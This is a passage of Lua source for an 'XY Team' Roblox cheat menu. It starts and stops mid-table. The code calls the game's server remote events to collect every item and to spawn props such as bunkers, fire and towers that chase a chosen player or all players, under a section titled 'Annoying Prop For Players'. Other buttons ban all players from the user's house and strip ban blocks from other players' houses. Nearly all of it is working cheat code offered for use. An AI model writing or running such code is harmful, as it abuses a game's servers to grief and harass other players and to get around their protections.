        "TakeOut", "Weights", "Mop", "Basketball", "LaundryBasket", "Box", "Shovel", "Bucket",
        "WateringCan", "Cones", "StopSign", "FireX", "Wrench", "Axe", "Hammer", "Guitar",
        "Roses", "Present", "Camcorder", "ElectricGuitar", "Microphone", "Balloon",
        "FishingRod", "Umbrella", "Marshmello", "HandRadio", "Binocks", "FlashLight",
        "GhostMeter", "CreditCardGirl", "DuffleBagMoney", "Money", "CreditCardBoy", "DuffleBag",
        "Bomb", "Bow", "SwordWood", "Sniper", "Assault", "Glock", "GlockBrown", "Shotgun",
        "Cuffs", "Taser", "PlaneTicket", "Hairbrush", "Toothbrush", "Trophy", "SWATShield",
        "Ear", "Medicine", "BabyMonkey", "BabyBottle", "BabyHippo", "BabyGirl", "BabyBoy",
        "Licence", "Paper", "ClipBoard", "Ticket", "Envelope", "Book", "Sign", "Paperbag",
        "Laptop", "Ipad", "Iphone", "SprayCan", "PaintRoller", "BrushAndPalette", "SketchBook",
        "BoxOfChocolates", "Cupcake", "DessertTray", "ChineseTray", "SubwayTray", "Boombox",
        "DSLR Camera", "Megaphone", "ClapperBoard", "Lipstick", "PowderCompactBrush",
        "Sparkler", "AnimalCatBlack", "AnimalCatBrown", "AnimalCatCarrier", "AnimalCatGrey",
        "AnimalCatTan", "AnimalCatWhite", "AnimalDogBlack", "AnimalDogBrown", "AnimalDogGrey",
        "AnimalDogTan", "AnimalDogWhite", "AnimalKittenBlack", "AnimalKittenBrown",
        "AnimalKittenCarrier", "AnimalKittenGrey", "AnimalKittenTan", "AnimalKittenWhite",
        "AnimalPuppyBlack", "AnimalPuppyBrown", "AnimalPuppyCarrier", "AnimalPuppyGrey",
        "AnimalPuppyTan", "AnimalPuppyWhite",
      }
      local findFirstChild19 = replicatedStorage:WaitForChild("RE"):FindFirstChild("1Too1l")

      if not findFirstChild19 then
        return
      end

      local function makeFolder(p7)
        local function getChildren5(instance6)
          for _, value50 in ipairs(instance6:GetChildren()) do
            if value50:IsA("Tool") and value50.Name == p7 then
              return true
            end
          end

          return false
        end

        return getChildren5(localPlayer22.Backpack)
          or v59 and getChildren5(v59)
          or getChildren5(localPlayer22:FindFirstChildOfClass("StarterGear")
            or Instance.new("Folder"))
      end

      local list8 = {}

      for _, value51 in ipairs(list7) do
        if not makeFolder(value51) then
          table.insert(list8, value51)
        end
      end

      if #list8 == 0 then
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "You already have all the items",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
        return
      end

      v59:WaitForChild("HumanoidRootPart").Anchored = true
      local cameraType = currentCamera3.CameraType
      local cameraSubject = currentCamera3.CameraSubject

      currentCamera3.CameraType = Enum.CameraType.Scriptable
      currentCamera3.CFrame = CFrame.new(
        -28.4476147, -114.799881, 40.9905739, 0.774168968, 0.24523823, -0.583541453,
        -1.9316543e-8, 0.921896994, 0.387434989, 0.632979035, -0.299940139, 0.71370405
      )

      for _, value52 in ipairs(list8) do
        findFirstChild19:InvokeServer("PickingTools", value52)
      end

      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "You got missing items!",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })

      currentCamera3.CameraType = cameraType
      currentCamera3.CameraSubject = cameraSubject

      wait(1)
      local screenGui = players.LocalPlayer:WaitForChild("PlayerGui")
        :FindFirstChild("ScreenGui")

      if screenGui then
        screenGui:Destroy()
      end

      v59.HumanoidRootPart.Anchored = false
    end,
  })
  Tab:AddButton({
    Name = "Drop All Items",
    Callback = function()
      local localPlayer23 = players.LocalPlayer

      local function findFirstChild20()
        local v60 = localPlayer23.Character
        local v61 = localPlayer23:FindFirstChild("Backpack")

        if v60 and v61 then
          for _, value53 in ipairs(v60:GetChildren()) do
            if value53:IsA("Tool") then
              value53.Parent = v61
            end
          end
        end
      end

      findFirstChild20()

      local getChildren6 = players.LocalPlayer.Backpack:GetChildren()

      for k = 1, #getChildren6 do
        local object2 = getChildren6[k]

        if object2:IsA("Tool") then
          object2.Parent = players.LocalPlayer.Character
        end
      end

      wait(0)
      local localPlayer24 = players.LocalPlayer

      local function findFirstChild21()
        local v62 = localPlayer24.Character
        local v63 = localPlayer24:FindFirstChild("Backpack")

        if v62 and v63 then
          for _, value54 in ipairs(v62:GetChildren()) do
            if value54:IsA("Tool") then
              value54.Parent = v63
            end
          end
        end
      end

      findFirstChild21()

      wait(0)
      local localPlayer25 = players.LocalPlayer

      for _, value55 in pairs({
        localPlayer25.Backpack, localPlayer25.Character or localPlayer25.CharacterAdded:Wait(),
      }) do
        for _, value56 in pairs(value55:GetChildren()) do
          if value56:IsA("Tool") then
            for _, handle1 in pairs(value56:GetDescendants()) do
              if handle1:IsA("BasePart") then
                handle1.CanCollide = true

                if handle1.Name == "Handle" then
                  handle1.Name = "Handle1"
                end
              end
            end
          end
        end
      end

      wait(0)
      local getChildren7 = players.LocalPlayer.Backpack:GetChildren()

      for m = 1, #getChildren7 do
        local object3 = getChildren7[m]

        if object3:IsA("Tool") then
          object3.Parent = players.LocalPlayer.Character
        end

        wait(0)
      end

      wait(4)
      local localPlayer26 = players.LocalPlayer

      local function findFirstChild22()
        local v64 = localPlayer26.Character
        local v65 = localPlayer26:FindFirstChild("Backpack")

        if v64 and v65 then
          for _, value57 in ipairs(v64:GetChildren()) do
            if value57:IsA("Tool") then
              value57.Parent = v65
            end
          end
        end
      end

      findFirstChild22()

      local localPlayer27 = players.LocalPlayer

      for _, value58 in pairs({
        localPlayer27.Backpack, localPlayer27.Character or localPlayer27.CharacterAdded:Wait(),
      }) do
        for _, value59 in pairs(value58:GetChildren()) do
          if value59:IsA("Tool") then
            for _, handle in pairs(value59:GetDescendants()) do
              if handle:IsA("BasePart") then
                handle.CanCollide = true

                if handle.Name == "Handle1" then
                  handle.Name = "Handle"
                end
              end
            end
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Trails 」" })

  localPlayer3 = players.LocalPlayer
  value8 = false
  v24 = "Skibidi"
  cframe = CFrame.new(1201.5882568359, 50, 1227.5556640625)
  v25 = {
    ["Trailing Blocks"] = { PropType = "QuarterFloor", PropCategory = "Building" },
    ["Trailing Bunkers"] = { PropType = "BigGunBunker", PropCategory = "Building" },
    ["Trailing Fire"] = { PropType = "TorchFireLong", PropCategory = "Torch" },
    ["Trailing Blue Lights"] = { PropType = "DanceMachineCouple", PropCategory = "Lights" },
    ["Trailing Dance Machine"] = { PropType = "DanceMachineCouple", PropCategory = "Screens" },
    ["Trailing Snowman"] = { PropType = "ChristmasSnowman", PropCategory = "Christmas" },
    ["Trailing Trampoline"] = { PropType = "Summer2026Trampoline", PropCategory = "Carnival" },
    ["Trailing Horses"] = { PropType = "HorseBigBrown", PropCategory = "Horse" },
    ["Trailing Slip And Slide"] = {
      PropType = "Summer2026SlipAndSlide",
      PropCategory = "Carnival",
    },
    ["Trailing Dogs"] = { PropType = "AnimalDogStand", PropCategory = "Animals" },
  }
  Tab:AddDropdown({
    Name = "「 Select Trailing Prop 」",
    Default = nil,
    Options = {
      "Trailing Blocks", "Trailing Bunkers", "Trailing Fire", "Trailing Blue Lights",
      "Trailing Dance Machine", "Trailing Snowman", "Trailing Trampoline", "Trailing Horses",
      "Trailing Slip And Slide", "Trailing Dogs",
    },
    Callback = function(value60) v24 = value60 end,
  })

  function findFirstChild2()
    local v66 = localPlayer3.Character
    local v67 = localPlayer3.Backpack

    if v66 then
      if v66:FindFirstChild("PropMaker") then
        return true
      end
    end

    if v67 then
      if v67:FindFirstChild("PropMaker") then
        return true
      end
    end

    return false
  end

  function waitForChild()
    local v68 = localPlayer3.Character or localPlayer3.CharacterAdded:Wait()
    local humanoid3 = v68:WaitForChild("Humanoid")
    local cframe5 = v68.HumanoidRootPart.CFrame
    local v69 = v25[v24]

    if not v69 then
      return
    end

    humanoid3.WalkSpeed = 0
    humanoid3.JumpPower = 0

    replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s")
      :FireServer("ClearAllProps")
    task.wait(1)

    if not findFirstChild2() then
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(
        "PickingTools", "PropMaker"
      )
      task.wait(0.5)
    end

    local v70 = findFirstChild7()

    if v70 then
      humanoid3:EquipTool(v70)
    end

    task.wait(0.5)
    replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
      "RequestingPropName", v69.PropType, v69.PropCategory
    )
    v68.HumanoidRootPart.CFrame = cframe
    task.wait(0.5)

    for n = 1, 15 do
      if not value8 then
        break
      end

      local propMaker = v68:FindFirstChild("PropMaker")

      if propMaker then
        local toolPropMake = propMaker:FindFirstChild("Tool_PropMake")

        if toolPropMake then
          toolPropMake:FireServer(workspace:FindFirstChild("Model")
            and workspace.Model:FindFirstChild("CornerHills"), cframe.Position)
        end
      end

      task.wait(0.9)
    end

    v68.HumanoidRootPart.CFrame = cframe5

    humanoid3.WalkSpeed = 16
    humanoid3.JumpPower = 50
  end

  function findFirstChild7()
    local v71 = localPlayer3.Character
    local v72 = localPlayer3.Backpack

    if v71 then
      local propMaker2 = v71:FindFirstChild("PropMaker")

      if propMaker2 then
        return propMaker2
      end
    end

    if v72 then
      local propMaker3 = v72:FindFirstChild("PropMaker")

      if propMaker3 then
        return propMaker3
      end
    end

    return nil
  end

  function waitForChild2()
    local humanoidRootPart7 = (localPlayer3.Character
      or localPlayer3.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
    local findFirstChild23 = workspace:FindFirstChild("WorkspaceCom")
      and workspace.WorkspaceCom:FindFirstChild("001_TrafficCones")
    local v73 = "Prop" .. localPlayer3.Name

    if not findFirstChild23 then
      return
    end

    while value8 do
      for _, value61 in ipairs(findFirstChild23:GetChildren()) do
        if value61.Name == v73 then
          local setCurrentCFrame = value61:FindFirstChild("SetCurrentCFrame")

          if setCurrentCFrame then
            setCurrentCFrame:InvokeServer(humanoidRootPart7.CFrame)
          end
        end
      end

      task.wait(0.1)
    end
  end

  Tab:AddToggle({
    Name = "「 Start 」",
    Default = false,
    Callback = function(value62)
      value8 = value62

      if value62 then
        v23 = task.spawn(function()
          waitForChild()

          if value8 then
            waitForChild2()
          end
        end)
      else
        pcall(function()
          replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s")
            :FireServer("ClearAllProps")
        end)
        local v74 = localPlayer3.Character

        if v74 then
          local humanoid4 = v74:FindFirstChild("Humanoid")

          if humanoid4 then
            humanoid4.WalkSpeed = 16
            humanoid4.JumpPower = 50
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Trails for target 」" })
  Tab:AddParagraph(
    "WARNING!",
    "it works, but I don't recommend using it during the summer carnival update cuz  if random a player is on this  carnival place its  blockin props."
  )

  getgenv().SharedPlayersList = {}
  getgenv().SharedChasingPlayer = nil

  list2 = {}
  localPlayer4 = players.LocalPlayer
  object = replicatedStorage

  function getPlayers()
    local sharedPlayersList = {}

    for _, value63 in ipairs(players:GetPlayers()) do
      if value63 ~= localPlayer4 then
        table.insert(sharedPlayersList, value63.Name)
      end
    end

    getgenv().SharedPlayersList = sharedPlayersList

    for _, value64 in ipairs(list2) do
      if value64.object and value64.object.Refresh then
        pcall(function() value64.object:Refresh(getgenv().SharedPlayersList, true) end)
      end
    end

    if getgenv().SharedChasingPlayer
      and not players:FindFirstChild(getgenv().SharedChasingPlayer) then
      getgenv().SharedChasingPlayer = nil

      for _, value65 in ipairs(list2) do
        if value65.object and value65.object.Set then
          pcall(function() value65.object:Set("") end)
        end
      end
    end
  end

  function RegisterDropdown(object4)
    table.insert(list2, { object = object4 })
  end

  runService.Heartbeat:Connect(function()
    if tick() % 10 < 0.1 then
      getPlayers()
    end
  end)

  players.PlayerAdded:Connect(getPlayers)
  players.PlayerRemoving:Connect(getPlayers)

  getPlayers()
  value9 = false
  v27 = "Trailing Blocks"
  v28 = localPlayer4
  cframe2 = CFrame.new(1201.5882568359, 50, 1227.5556640625)
  v29 = {
    ["Trailing Blocks"] = { dfghjk = "QuarterFloor", qazwsx = "Building" },
    ["Trailing Bunkers"] = { dfghjk = "BigGunBunker", qazwsx = "Building" },
    ["Trailing Fire"] = { dfghjk = "TorchFireLong", qazwsx = "Torch" },
    ["Trailing Horses"] = { dfghjk = "HorseBigBrown", qazwsx = "Horse" },
    ["Trailing Blue Lights"] = { dfghjk = "LightsSpotLightToothpaste", qazwsx = "Lights" },
    ["Trailing Dance Machine"] = { dfghjk = "DanceMachineCouple", qazwsx = "Screens" },
    ["Trailing Snowman"] = { dfghjk = "ChristmasSnowman", qazwsx = "Christmas" },
    ["Trailing Trampoline"] = { dfghjk = "Summer2026Trampoline", qazwsx = "Carnival" },
    ["Trailing Slip And Slide"] = { dfghjk = "Summer2026SlipAndSlide", qazwsx = "Carnival" },
    ["Trailing Dogs"] = { dfghjk = "AnimalDogStand", qazwsx = "Animals" },
  }
  RegisterDropdown((Tab:AddDropdown({
    Name = "「 Select Player 」",
    Default = "",
    Options = getgenv().SharedPlayersList,
    Callback = function(value66)
      if value66 and value66 ~= "" then
        for _, value67 in ipairs(players:GetPlayers()) do
          if value67.Name == value66 then
            v28 = value67
            getgenv().SharedChasingPlayer = value66
            break
          end
        end
      else
        v28 = localPlayer4
        getgenv().SharedChasingPlayer = nil
      end
    end,
  })))
  Tab:AddDropdown({
    Name = "「 Select Trailing Prop 」",
    Default = "Trailing Blocks",
    Options = {
      "Trailing Blocks", "Trailing Bunkers", "Trailing Fire", "Trailing Horses",
      "Trailing Blue Lights", "Trailing Dance Machine", "Trailing Snowman",
      "Trailing Trampoline", "Trailing Slip And Slide", "Trailing Dogs",
    },
    Callback = function(value68) v27 = value68 end,
  })

  function findFirstChild()
    if not v28 or v28 == localPlayer4 then
      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "no player selected!",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })
      return
    end

    while value9 do
      task.wait(0.1)
      local v75 = v28.Character

      if v75 then
        local humanoidRootPart8 = v75:FindFirstChild("HumanoidRootPart")

        if humanoidRootPart8 then
          local workspaceCom = workspace:FindFirstChild("WorkspaceCom")

          if workspaceCom then
            local findFirstChild24 = workspaceCom:FindFirstChild("001_TrafficCones")

            if findFirstChild24 then
              local v76 = "Prop" .. localPlayer4.Name

              for _, value69 in ipairs(findFirstChild24:GetChildren()) do
                if value69.Name == v76 then
                  local setCurrentCFrame2 = value69:FindFirstChild("SetCurrentCFrame")

                  if setCurrentCFrame2 then
                    setCurrentCFrame2:InvokeServer(humanoidRootPart8.CFrame)
                  end
                end
              end
            end
          end
        end
      end
    end
  end

  function findFirstChild8(p8)
    local v77 = p8.Character
    local propMaker4 = v77
    local v78 = p8.Backpack

    if v77 then
      propMaker4 = v77:FindFirstChild("PropMaker")
    end

    return propMaker4 or v78 and v78:FindFirstChild("PropMaker")
  end

  function findFirstChild9(p9)
    local v79 = p9.Character
    local v80 = p9.Backpack

    if v79 then
      local propMaker5 = v79:FindFirstChild("PropMaker")

      if propMaker5 then
        return propMaker5
      end
    end

    if v80 then
      local propMaker6 = v80:FindFirstChild("PropMaker")

      if propMaker6 then
        return propMaker6
      end
    end

    return nil
  end

  function waitForChild4()
    if not v28 or v28 == localPlayer4 then
      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "Select a player before starting!",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })
      return
    end

    local v81 = localPlayer4.Character or localPlayer4.CharacterAdded:Wait()
    local humanoid5 = v81:WaitForChild("Humanoid")
    local cframe6 = v81.HumanoidRootPart.CFrame
    local v82 = v29[v27]

    if not v82 then
      return
    end

    humanoid5.WalkSpeed = 0
    humanoid5.JumpPower = 0

    object:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllProps")
    task.wait(1)

    if not findFirstChild8(localPlayer4) then
      object:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer("PickingTools", "PropMaker")
      task.wait(0.5)
    end

    local v83 = findFirstChild9(localPlayer4)

    if v83 then
      humanoid5:EquipTool(v83)
    end

    task.wait(0.5)
    object:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
      "RequestingPropName", v82.dfghjk, v82.qazwsx
    )
    v81.HumanoidRootPart.CFrame = cframe2
    task.wait(0.5)

    for i6 = 1, 15 do
      if not value9 then
        break
      end

      local propMaker7 = v81:FindFirstChild("PropMaker")

      if propMaker7 then
        local toolPropMake2 = propMaker7:FindFirstChild("Tool_PropMake")

        if toolPropMake2 then
          toolPropMake2:FireServer(workspace:FindFirstChild("Model")
            and workspace.Model:FindFirstChild("CornerHills"), cframe2.Position)
        end
      end

      task.wait(0.9)
    end

    v81.HumanoidRootPart.CFrame = cframe6

    humanoid5.WalkSpeed = 16
    humanoid5.JumpPower = 50
  end

  Tab:AddToggle({
    Name = "「 Start 」",
    Default = false,
    Callback = function(value70)
      value9 = value70

      if value70 then
        if not v28 or v28 == localPlayer4 then
          starterGui:SetCore("SendNotification", {
            Title = "XY Team",
            Text = "Select a player before starting!",
            Duration = 3,
            Icon = "rbxassetid://130069738634749",
          })
          value9 = false
          return
        end

        v26 = task.spawn(function()
          waitForChild4()

          if value9 then
            findFirstChild()
          end
        end)
      else
        pcall(function()
          object:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllProps")
        end)
        local v84 = localPlayer4.Character

        if v84 then
          local humanoid6 = v84:FindFirstChild("Humanoid")

          if humanoid6 then
            humanoid6.WalkSpeed = 16
            humanoid6.JumpPower = 50
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Annoying Prop For Players 」" })

  localPlayer5 = players.LocalPlayer
  local cframe7 = CFrame

  local function f23(name, p10, p11, cframe8)
    local flag2 = false
    local tab = Tab
    local v85, v86
    tab:AddToggle({
      Name = name,
      Callback = function(value71)
        if value71 then
          if flag2 then
            return
          end

          flag2 = true
          v85 = task.spawn(function()
            replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
              unpack(args)
            )
            replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s")
              :FireServer("ClearAllProps")

            task.wait(1)
            local v87 = localPlayer5.Character or localPlayer5.CharacterAdded:Wait()
            local humanoid7 = v87:WaitForChild("Humanoid")
            local cframe9 = v87.HumanoidRootPart.CFrame

            humanoid7.WalkSpeed = 0
            humanoid7.JumpPower = 0

            replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(
              "PickingTools", "PropMaker"
            )
            task.wait(0.5)
            local propMaker8 = v87:FindFirstChild("PropMaker")
              or localPlayer5.Backpack:FindFirstChild("PropMaker")

            if propMaker8 then
              humanoid7:EquipTool(propMaker8)
            end

            task.wait(0.5)
            replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
              "RequestingPropName", p10, p11
            )
            v87.HumanoidRootPart.CFrame = cframe8
            task.wait(0.5)

            for i7 = 1, 15 do
              if not flag2 then
                break
              end

              v87:WaitForChild("PropMaker"):WaitForChild("Tool_PropMake"):FireServer(
                workspace:WaitForChild("Model"):WaitForChild("CornerHills"), cframe8.Position
              )
              task.wait(0.9)
            end

            v87.HumanoidRootPart.CFrame = cframe9

            humanoid7.WalkSpeed = 16
            humanoid7.JumpPower = 50

            task.wait(1)
            local v88 = "Prop" .. localPlayer5.Name
            local waitForChild8 = workspace:WaitForChild("WorkspaceCom")
              :WaitForChild("001_TrafficCones")
            local count2 = 1

            for _, value72 in ipairs(waitForChild8:GetChildren()) do
              if value72.Name == v88 then
                value72.Name = v88 .. count2
                count2 = count2 + 1
              end
            end

            task.wait(0.1)
            local list9 = {}

            for _, value73 in ipairs(waitForChild8:GetChildren()) do
              if value73.Name:match("^" .. v88 .. "%d+$") then
                table.insert(list9, value73)
              end
            end

            v86 = task.spawn(function()
              while flag2 do
                local list10 = {}

                for _, value74 in ipairs((players:GetPlayers())) do
                  if value74 ~= localPlayer5 then
                    table.insert(list10, value74)
                  end
                end

                if #list10 > 0 then
                  for index2, value75 in ipairs(list9) do
                    if not flag2 then
                      break
                    end

                    local v89 = list10[(index2 - 1) % #list10 + 1]

                    if v89 and v89.Character
                      and v89.Character:FindFirstChild("HumanoidRootPart") then
                      local setCurrentCFrame3 = value75:FindFirstChild("SetCurrentCFrame")

                      if setCurrentCFrame3 then
                        setCurrentCFrame3:InvokeServer(v89.Character.HumanoidRootPart.CFrame)
                      end
                    end
                  end
                end

                task.wait(0.1)
              end
            end)
          end)
        else
          flag2 = false

          if v85 then
            task.cancel(v85)
            v85 = nil
          end

          if v86 then
            task.cancel(v86)
            v86 = nil
          end

          local v90 = localPlayer5.Character

          if v90 then
            v90.HumanoidRootPart.Anchored = false
            local humanoid8 = v90:FindFirstChild("Humanoid")

            if humanoid8 then
              humanoid8.WalkSpeed = 16
              humanoid8.JumpPower = 50
            end
          end
        end
      end,
    })
  end

  local v91 = cframe7.new(1201.5882568359, 50, 1227.5556640625)

  f23("「 Trailing Bunkers All 」", "BigGunBunker", "Building", v91)
  f23("「 Trailing Stairs All 」", "FurnitureBleachers", "Furniture", v91)
  f23("「 Trailing Fire All 」", "TorchFireLong", "Torch", v91)
  f23("「 Trailing Horses All 」", "HorseBigBrown", "Horse", v91)
  f23("「 Trailing BLue Lights All 」", "LightsSpotLightToothpaste", "Lights", v91)
  f23("「 Trailing Dogs All 」", "AnimalDogStand", "Animals", v91)
  f23("「 Trailing Slip And Slide All 」", "Summer2026SlipAndSlide", "Carnival", v91)
  f23("「 Trailing Trampoline All 」", "Summer2026Trampoline", "Carnival", v91)
  f23("「 Trailing Dance Machine All 」", "DanceMachineCouple", "Screens", v91)
  f23("「 Trailing Transmission Towers All 」", "TransmissionTower", "Infrastructure", v91)

  Tab = window:MakeTab({
    Name = "「 House 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 House Host Function 」" })
  Tab:AddButton({
    Name = "Ban All From Your House *Build A House*",
    Callback = function()
      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "Done! (If it doesn't work Build a house)",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })
      local waitForChild9 = workspace:WaitForChild("001_Lots")

      local function findFirstChild25(p12)
        local findFirstChild26 = waitForChild9:FindFirstChild(p12.Name .. "House")

        if not findFirstChild26 then
          return
        end

        local permissionsDisallow = findFirstChild26:FindFirstChild("HousePickedByPlayer")
          and findFirstChild26.HousePickedByPlayer:FindFirstChild("HouseModel")
          and findFirstChild26.HousePickedByPlayer.HouseModel
            :FindFirstChild("Permissions:Disallow")

        if not permissionsDisallow then
          return
        end

        for _, value76 in pairs(players:GetPlayers()) do
          if value76 ~= p12 then
            args = { value76 }
            permissionsDisallow:FireServer(unpack(args))
          end
        end
      end

      for _, value77 in pairs(players:GetPlayers()) do
        findFirstChild25(value77)
      end

      players.PlayerAdded:Connect(function(p13)
        task.wait(1)
        findFirstChild25(p13)
      end)
    end,
  })
  Tab:AddButton({
    Name = "UnBan All From Your House *Build A House*",
    Callback = function()
      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "Done! (If it doesn't work Build a house)",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })
      local waitForChild10 = workspace:WaitForChild("001_Lots")

      local function findFirstChild27(p14)
        local findFirstChild28 = waitForChild10:FindFirstChild(p14.Name .. "House")

        if not findFirstChild28 then
          return
        end

        local permissionsAllow = findFirstChild28:FindFirstChild("HousePickedByPlayer")
          and findFirstChild28.HousePickedByPlayer:FindFirstChild("HouseModel")
          and findFirstChild28.HousePickedByPlayer.HouseModel
            :FindFirstChild("Permissions:Allow")

        if not permissionsAllow then
          return
        end

        for _, value78 in pairs(players:GetPlayers()) do
          if value78 ~= p14 then
            args = { value78 }
            permissionsAllow:FireServer(unpack(args))
          end
        end
      end

      for _, value79 in pairs(players:GetPlayers()) do
        findFirstChild27(value79)
      end

      players.PlayerAdded:Connect(function(p15)
        task.wait(1)
        findFirstChild27(p15)
      end)
    end,
  })
  Tab:AddSection({ Name = "「 House Unban 」" })

  value10 = nil
  instance = workspace["001_Lots"]

  function f3(name2, content)
    sanderXYdeluxui:MakeNotification({
      Name = name2,
      Content = content,
      Image = "rbxassetid://4483345998",
      Time = 3.5,
    })
  end

  function getChildren2()
    for _, value80 in ipairs(instance:GetChildren()) do
      if players:FindFirstChild(value80.Name:sub(1, -6)) then
        local housePickedByPlayer3 = value80:FindFirstChild("HousePickedByPlayer")

        local houseModel = housePickedByPlayer3
        houseModel = housePickedByPlayer3
          and value80.HousePickedByPlayer:FindFirstChild("HouseModel")

        if houseModel then
          for _, value81 in ipairs(houseModel:GetChildren()) do
            if value81.Name:find("BannedBlock") then
              f3("Unban", " Unlocked" .. value80.Number.Number.Value)
              value81:Destroy()
            end
          end
        end
      end
    end
  end

  runService.RenderStepped:Connect(function()
    if value10 then
      getChildren2()
    end
  end)
  Tab:AddToggle({
    Name = "「 Auto Unban 」",
    Default = false,
    Callback = function(value82) value10 = value82 end,
  })
  instance2 = workspace["001_Lots"]

  function f10(name3, content2)
    sanderXYdeluxui:MakeNotification({
      Name = name3,
      Content = content2,
      Image = "rbxassetid://4483345998",
      Time = 3.5,
    })
  end

  function getChildren3()
    for _, value83 in ipairs(instance2:GetChildren()) do
      if players:FindFirstChild(value83.Name:sub(1, -6)) then
        local housePickedByPlayer4 = value83:FindFirstChild("HousePickedByPlayer")

        local houseModel2 = housePickedByPlayer4
        houseModel2 = housePickedByPlayer4
          and value83.HousePickedByPlayer:FindFirstChild("HouseModel")

        if houseModel2 then
          for _, value84 in ipairs(houseModel2:GetChildren()) do
            if value84.Name:find("BannedBlock") then
              f10("Unban", "Unlocked" .. value83.Number.Number.Value)
              value84:Destroy()
            end
          end
        end
      end
    end
  end

  Tab:AddButton({ Name = "Unban", Callback = function() getChildren3() end })
  Section = Tab:AddSection({ Name = "「 House Music ID 」(GAMEPASS!)" })
  houseMusicTextBox = Tab:AddTextbox({
    Name = "「 Music ID [Only For House] 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value85) houseMusicId = value85 end,
  })

  Tab:AddButton({
    Name = "Play Music",
    Description = "The Music Is Only for the House",
    Callback = function()
      if houseMusicId and houseMusicId ~= "" then
        args = { "PickHouseMusicText", houseMusicId }
        replicatedStorage.RE:FindFirstChild("1Player1sHous1e"):FireServer(unpack(args))
      else
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "Please enter a valid Music ID!",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
      end
    end,
  })
  Tab:AddSection({ Name = "「 House Teleport 」" })
  Tab:AddParagraph("INFO", "From 1 to 15.")

  v30 = {
    ["1"] = CFrame.new(
      -23.4970779, 32.0248184, 428.582214, -0.999945521, 3.64639767e-8, -0.0104385689,
      3.69953632e-8, 1, -5.07129947e-8, 0.0104385689, -5.10964107e-8, -0.999945521
    ),
    ["2"] = CFrame.new(
      149.726379, 32.0248222, 427.179504, -0.999974489, 3.9855319e-9, -0.00714386534,
      3.71777098e-9, 1, 3.74945124e-8, 0.00714386534, 3.74669966e-8, -0.999974489
    ),
    ["3"] = CFrame.new(
      254.710327, 32.0248222, 426.875793, -0.999447465, -3.91495014e-8, -0.033238437,
      -3.99564328e-8, 1, 2.36128557e-8, 0.033238437, 2.4927898e-8, -0.999447465
    ),
    ["4"] = CFrame.new(
      253.590363, 32.0248222, 398.252167, 0.99995625, -6.32453923e-10, 0.00935398508,
      4.91626961e-10, 1, 1.5057589e-8, -0.00935398508, -1.50523309e-8, 0.99995625
    ),
    ["5"] = CFrame.new(
      149.751587, 32.0248222, 396.567566, 1, -9.32486977e-10, -9.83117843e-7, 9.32469768e-10, 1,
      -1.74096861e-8, 9.83117843e-7, 1.74096861e-8, 1
    ),
    ["6"] = CFrame.new(
      -22.0458107, 32.0248222, 396.969849, 1, -2.52829269e-9, -0.00000480806057, 2.5279927e-9,
      1, -6.23849417e-8, 0.00000480806057, 6.23849346e-8, 1
    ),
    ["7"] = CFrame.new(
      -190.550629, 32.0248222, -256.015137, -0.999974549, 2.10321782e-9, -0.00713396119,
      1.9429518e-9, 1, 2.2472145e-8, 0.00713396119, 2.24577121e-8, -0.999974549
    ),
    ["8"] = CFrame.new(
      -350.46228, 32.0248222, -257.744568, -0.999974549, 1.4000926e-9, -0.00713396491,
      8.73118577e-10, 1, 7.38714334e-8, 0.00713396491, 7.38633261e-8, -0.999974549
    ),
    ["9"] = CFrame.new(
      -453.591156, 34.0249939, -257.027618, -0.999998748, -8.43386416e-10, 0.00159270153,
      -7.50793372e-10, 1, 5.81364183e-8, -0.00159270153, 5.81351465e-8, -0.999998748
    ),
    ["10"] = CFrame.new(
      -456.530273, 34.0249939, -282.747925, 0.999540269, 1.33926414e-9, 0.0303182304,
      -2.93373881e-10, 1, -3.45015216e-8, -0.0303182304, 3.44767663e-8, 0.999540269
    ),
    ["11"] = CFrame.new(
      -351.4133, 34.0249939, -283.345154, 0.999873936, 8.95602028e-8, 0.0158771873,
      -9.031465e-8, 1, 4.6800352e-8, -0.0158771873, -4.82283973e-8, 0.999873936
    ),
    ["12"] = CFrame.new(
      -193.819321, 34.0249939, -283.245453, 0.999609292, -8.39114223e-10, 0.0279510207,
      4.85008755e-10, 1, 1.26755646e-8, -0.0279510207, -1.26570558e-8, 0.999609292
    ),
    ["13"] = CFrame.new(
      -401.707642, 66.0249939, -442.865204, -0.00537203904, -4.19515516e-8, 0.999985576,
      4.7715023e-8, 1, 4.22084874e-8, -0.999985576, 4.79410822e-8, -0.00537203904
    ),
    ["14"] = CFrame.new(
